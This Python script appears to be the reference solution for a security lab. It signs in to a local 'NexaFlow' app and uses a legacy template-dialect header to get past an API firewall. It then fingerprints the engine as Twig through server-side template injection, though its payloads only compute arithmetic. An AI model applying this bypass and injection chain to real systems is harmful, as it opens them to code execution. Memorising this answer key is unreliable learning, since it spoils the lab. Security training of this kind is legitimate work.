#!/usr/bin/env python3
"""REST-VH-01 Partner messages v3: a dialect header behind the firewall. Reference solution.

    python3 solution.py --app http://127.0.0.1:8580 --operands 4821 7356

--operands are the two numbers the lab page shows (they change at every reset). The script finds the dialect
header in the v1 OpenAPI document, shows the API firewall refusing the standard delimiters, fingerprints the
legacy dialect as Twig and makes the server compute the designated product. Python 3 standard library only.
Exit status 0: the product was computed by the server; 1: a step was blocked (the patched build stops at step 3).
"""
from __future__ import annotations

import argparse
import html
import http.cookiejar
import json
import re
import sys
import urllib.error
import urllib.parse
import urllib.request

MESSAGE = "/api/v3/partner/messages/render"


class Blocked(Exception):
    """A step did not work: the patched build stops the chain here."""


class Response:
    def __init__(self, status: int, headers, text: str):
        self.status, self.headers, self.text = status, headers, text

    def json(self):
        return json.loads(self.text) if self.text else None


class NexaFlow:
    """NexaFlow through the gateway: a signed-in browser session for pages, the account's API key for the API."""

    def __init__(self, app: str, user: str, password: str):
        self.app = app.rstrip("/")
        self.browser = urllib.request.build_opener(urllib.request.HTTPCookieProcessor(http.cookiejar.CookieJar()))
        self.post_form("/login", {"username": user, "password": password})
        match = re.search(r"nfk_[0-9a-f]{32}", self.page("/account"))
        if not match:
            raise Blocked(f"could not sign in to NexaFlow as {user}")
        self.key = match.group(0)

    def page(self, path: str) -> str:
        with self.browser.open(self.app + path, timeout=60) as resp:
            return resp.read().decode()

    def post_form(self, path: str, fields: dict) -> tuple[int, str]:
        token = re.search(r'name="csrf_token" value="([^"]+)"', self.page(path)).group(1)
        data = urllib.parse.urlencode({**fields, "csrf_token": html.unescape(token)}).encode()
        try:
            with self.browser.open(self.app + path, data, timeout=60) as resp:
                return resp.status, resp.read().decode()
        except urllib.error.HTTPError as err:
            return err.code, err.read().decode()

    def api(self, method: str, path: str, body=None, headers: dict | None = None,
            content_type: str = "application/json") -> Response:
        hdrs = {"X-API-Key": self.key, **(headers or {})}
        data = None
        if body is not None:
            data = body.encode() if isinstance(body, str) else json.dumps(body).encode()
            hdrs["Content-Type"] = content_type
        req = urllib.request.Request(self.app + path, data=data, method=method, headers=hdrs)
        try:
            with urllib.request.urlopen(req, timeout=60) as resp:
                return Response(resp.status, resp.headers, resp.read().decode())
        except urllib.error.HTTPError as err:
            return Response(err.code, err.headers, err.read().decode())


def solve(args) -> str:
    a, b = args.operands
    nf = NexaFlow(args.app, args.user, args.password)
    print(f"[0] signed in as {args.user}; API key {nf.key[:8]}…")

    # 1. The retired v1 document still describes the header partners' old templates need.
    v1 = nf.api("GET", "/api/v1/openapi.json").json()
    header = next(p for p in v1["paths"]["/partner/messages/render"]["post"]["parameters"]
                  if p["name"] == "X-Template-Dialect")
    print(f"[1] v1 OpenAPI: {header['name']} = {header['schema']['enum']}  ({header['description']})")

    # 2. The v3 firewall refuses the standard delimiters in every decoded value.
    blocked = nf.api("POST", MESSAGE, {"template": "invoice-issued", "body": "{{ 7*7 }}"})
    print(f"[2] standard delimiters: {blocked.status} {blocked.headers.get('X-Firewall-Rule')}")

    # 3. The legacy dialect: [[ … ]] is evaluated, and 7*'7' = 49 says Twig (Jinja2 would repeat the string).
    legacy = {"X-Template-Dialect": "legacy"}
    probe = nf.api("POST", MESSAGE, {"template": "invoice-issued", "body": "Probe [[ 7*'7' ]] end"}, legacy)
    if probe.status != 200 or "Probe 49 end" not in probe.json()["html"]:
        raise Blocked("step 3: the legacy dialect does not evaluate expressions "
                      f"({probe.status}: {probe.text[:200]})")
    print("[3] legacy dialect evaluates [[ 7*'7' ]] = 49: Twig")

    # 4. The designated product, computed by the server.
    result = nf.api("POST", MESSAGE, {"template": "invoice-issued", "body": f"Ref [[ {a}*{b} ]]"}, legacy)
    if result.status != 200 or f"Ref {a * b}" not in result.json()["html"]:
        raise Blocked(f"step 4: the product was not computed ({result.status}: {result.text[:200]})")
    print(f"[4] the message shows Ref {a * b}")
    return str(a * b)


def main() -> int:
    parser = argparse.ArgumentParser(description=__doc__.splitlines()[0])
    parser.add_argument("--app", default="http://127.0.0.1:8580", help="NexaFlow base URL")
    parser.add_argument("--operands", nargs=2, type=int, required=True, metavar=("A", "B"),
                        help="the two numbers shown on the lab page")
    parser.add_argument("--user", default="tom.becker")
    parser.add_argument("--password", default="NexaFlow!2026")
    args = parser.parse_args()
    try:
        value = solve(args)
    except Blocked as exc:
        print(f"BLOCKED at {exc}")
        return 1
    print(f"OBJECTIVE: the server computed {args.operands[0]} x {args.operands[1]} = {value}")
    return 0


if __name__ == "__main__":
    sys.exit(main())
